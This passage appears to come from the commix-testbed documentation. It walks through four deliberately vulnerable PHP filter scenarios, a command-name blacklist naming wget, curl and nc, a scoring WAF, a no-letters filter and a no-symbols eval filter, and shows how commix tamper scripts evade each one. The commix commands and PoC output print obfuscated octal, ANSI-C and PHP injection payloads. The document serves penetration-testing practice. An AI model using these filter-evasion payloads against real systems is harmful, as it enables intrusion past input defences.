A dozen common shell/recon command names (`cat`, `ls`, `wget`, `curl`, `nc`, `bash`, `python`, `perl`, `chmod`, `base64`, `id`, `whoami`, `uname`, `echo`, `sleep`) are blocked as whole words, case-insensitively - the list names programs, not syntax, so every separator, quote and `$(...)` itself still passes through untouched. Nothing here names a particular shell, so PHP's `exec()` reaches its own default, which on this (and most Debian/Ubuntu) targets is `dash`, not `bash`. `ansiquote`/`ansiquoteoctal` rewrite a command name as ANSI-C quoted hex/octal (`$'\143\141\164'`), which is `bash`/`ksh`/`zsh` syntax - used as a command name under `dash` it fails outright ("not found") rather than expanding. `printfoctal` rewrites the same names as a command substitution around `printf`'s own octal escapes (`$(printf '\143\141\164')`) instead, which is plain POSIX and reaches every blacklisted name commix's own payloads need, including `echo` and `sleep` - the one word nothing here hides it behind is `printf` itself, simply never listed.

```bash
python commix.py --url="http://commix-testbed/scenarios/filters/command_name_blacklist.php" --data="addr=127.0.0.1" --tamper="printfoctal"
```

**PoC:**

```text
Identified the following injection point(s) with a total of 67 HTTP(S) requests:
Parameter: addr (POST)
 * Technique: Results-based
 * Type: Classic command injection
 * Payload: $(printf '\102\121\115');$(printf '\145\143\150\157') $(printf '\115\130\120\122\116\126')$((24+57))$($(printf '\145\143\150\157') $(printf '\115\130\120\122\116\126'))$(printf '\115\130\120\122\116\126');

 * Technique: Time-based
 * Type: Blind command injection
 * Payload: $(printf '\102\121\115');ZLOH=$($(printf '\145\143\150\157') $(printf '\110\131\107\101\130\127'));ZLOH1=${#ZLOH};$(printf '\163\154\145\145\160') $((5*(6==$ZLOH1)));

 * Technique: File-based
 * Type: Blind command injection
 * Payload: $(printf '\102\121\115');$(printf '\145\143\150\157') $(printf '\120\111\102\107\120\130') >$(printf '\057\166\141\162\057\167\167\167\057\150\164\155\154\057\120\111\102\107\120\130\056\164\170\164');
Web application technology: 'Apache 2.4.7, PHP 5.5.9'
Command shell type: 'POSIX'
```

---

#### 15. [waf_phpids.php](https://github.com/commixproject/commix-testbed/blob/master/scenarios/filters/waf_phpids.php)  
A converged filter sits in front of the page itself, the way DVWA's own bundled PHPIDS integration scores a request rather than matching it against one rule - its own 403 and no app output at all once several independent signatures (a literal space, `${IFS}`, a bare shell metacharacter, `$(...)`, a bare hyphen, the word `sleep`) add up past a threshold. A space or `${IFS}` alone already crosses it; nothing else here does on its own, nor in combination. commix detects the block on the plain, untampered request, applies its first WAF-evasion tier automatically, and - finding that one still blocked, since its `space2ifs` substitution carries `${IFS}` right past the same signature it was meant to dodge - escalates on its own to the next tier, whose `space2htab` reaches a tab instead and needs no signature here to answer for.

```bash
python commix.py --url="http://commix-testbed/scenarios/filters/waf_phpids.php" --data="addr=127.0.0.1" --os-cmd="id"
```

**PoC (verified against commix-testbed, no options beyond the target needed):**

```text
[info] Checking whether some kind of WAF/IPS is protecting the target.
[warning] It seems some kind of WAF/IPS is protecting the target.
[warning] Still being blocked, so stepping the evasion up to the 'rev', 'randomcase', 'xforwardedfor', 'dollaratsigns', 'space2htab' tamper scripts.
[info] POST parameter 'addr' appears to be injectable via results-based classic command injection technique.
[info] Bypassed the WAF/IPS by using the 'rev', 'randomcase', 'xforwardedfor', 'dollaratsigns', 'space2htab' tamper scripts.
```

---

#### 16. [no_letters.php](https://github.com/commixproject/commix-testbed/blob/master/scenarios/filters/no_letters.php)  
A blind sink rejects the value outright if it contains a single ASCII letter, upper or lower case - every digit, separator and quoting character still passes through untouched, and `exec()` runs the command through `bash` rather than the target's own default shell. ANSI-C quoting spells a word out as `$'\NNN\NNN...'`, one octal escape per character, nothing but digits and a backslash - `ansiquoteoctal` reaches it directly. Against a stricter POSIX shell without this quoting (e.g. `dash`), the only letter-free primitive left is filename globbing - `?` matching any one character, resolved by the shell itself against `/bin` - which `noletters` falls back to, though it only lands where no other file in `/bin` shares the glob's length, and gives up outright wherever one does.

```bash
python commix.py --url="http://commix-testbed/scenarios/filters/no_letters.php" --data="addr=127.0.0.1" --tamper="ansiquoteoctal"
```

**PoC (verified against commix-testbed):**

```text
Identified the following injection point(s) with a total of 70 HTTP(S) requests:
Parameter: addr (POST)
 * Technique: Results-based
 * Type: Classic command injection
 * Payload: 127.0.0.1;echo YFNWFO$((18+79))$(echo YFNWFO)YFNWFO;

 * Technique: File-based
 * Type: Blind command injection
 * Payload: 127.0.0.1;echo DAUPCV >/var/www/commix-testbed.com/public_html/DAUPCV.txt;
Web application technology: 'Apache 2.4.7, PHP 5.5.9'
Command shell type: 'POSIX'
```

What is printed there is the payload of record - the payload as it was built, before the script
rewrote it. `-v` prints each one as it actually goes out, which is where the quoting shows:

```text
[payload] $'\127\121\107';$'\145\143\150\157' $'\122\106\106\121\120\110' >$'\057\166\141\162\057\167\167\167\057\143\157\155\155\151\170\055\164\145\163\164\142\145\144\056\143\157\155\057\160\165\142\154\151\143\137\150\164\155\154\057\122\106\106\121\120\110\056\164\170\164';
```

---

#### 17. [no_symbols_eval.php](https://github.com/commixproject/commix-testbed/blob/master/scenarios/filters/no_symbols_eval.php)  
A PHP `eval()` sink rejects the value if it contains a quote of either kind, a digit, an underscore, a dollar sign, a semicolon or a space - six characters blocked at once, ruling out a literal number, a variable reference, a string and the usual way of ending one statement and starting the next, all in a single rule. None of the six is actually needed to run PHP code: a closing `?>` tag ends a statement exactly as `;` would; a literal integer is `true` added to itself that many times, a boolean the moment arithmetic touches it; and an empty string is the keyword `NULL`, read back as the same nothing once `.` concatenation touches it. `phpnosymbols` rewrites a payload for exactly these three symbols, paired with `space2htab` for the filtered space and `--skip-calc` since the decision payload's own arithmetic probe would otherwise still carry a `$` inside the shell command it runs.

```bash
python commix.py --url="http://commix-testbed/scenarios/filters/no_symbols_eval.php" --data="addr=x" --eval=php --tamper="phpnosymbols,space2htab" --skip-calc
```

**PoC (verified against commix-testbed, all four techniques confirmed):**

```text
Identified the following injection point(s) with a total of 88 HTTP(S) requests:
Parameter: addr (POST)
 * Technique: Results-based
 * Type: Classic code injection
 * Payload: x.print(`echo	KQFHVI`.`echo	KQFHVI`.`echo	KQFHVI`)?>

 * Technique: Boolean-based
 * Type: Blind code injection
 * Payload: x.((strlen(rtrim(`echo	ADFXED`,	chr(10)))==6)?"":exit())?>

 * Technique: Time-based
 * Type: Blind code injection
 * Payload: x.sleep(5*(6==strlen(rtrim(`echo	CNEPGH`,	chr(10)))))?>

 * Technique: File-based
 * Type: Blind code injection
 * Payload: x.`echo	BSYJVE	>/tmp/ZCNSKS.txt`.((strlen(rtrim(`cat	/tmp/ZCNSKS.txt`,	chr(10)))==6)?"":exit())?>
Web application technology: 'Apache 2.4.7, PHP 5.5.9'
Command shell type: 'POSIX'
```

Again the payload of record: the digits and the quotes the filter rejects are still in it there,
and it is on the way out that `phpnosymbols` writes each of them as something the filter passes -
`6` as `true` added to itself six times, `""` as `NULL`. `-v` prints what goes out.
